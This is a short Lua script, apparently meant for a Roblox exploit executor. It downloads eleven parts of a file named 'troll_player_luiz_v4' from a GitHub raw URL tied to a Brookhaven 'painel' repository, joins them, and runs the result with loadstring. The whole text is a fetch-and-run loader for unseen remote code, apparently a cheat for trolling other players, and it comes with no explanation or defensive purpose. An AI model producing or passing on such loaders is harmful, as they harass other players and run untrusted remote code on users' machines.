local base = "https://raw.githubusercontent.com/mafioso09876567890-bot/painel-abraco-brookhaven/main/"
local partes = {}
for i = 1, 11 do
    partes[i] = game:HttpGet(base .. string.format("troll_player_luiz_v4_p%02d.txt", i))
end
loadstring(table.concat(partes))()
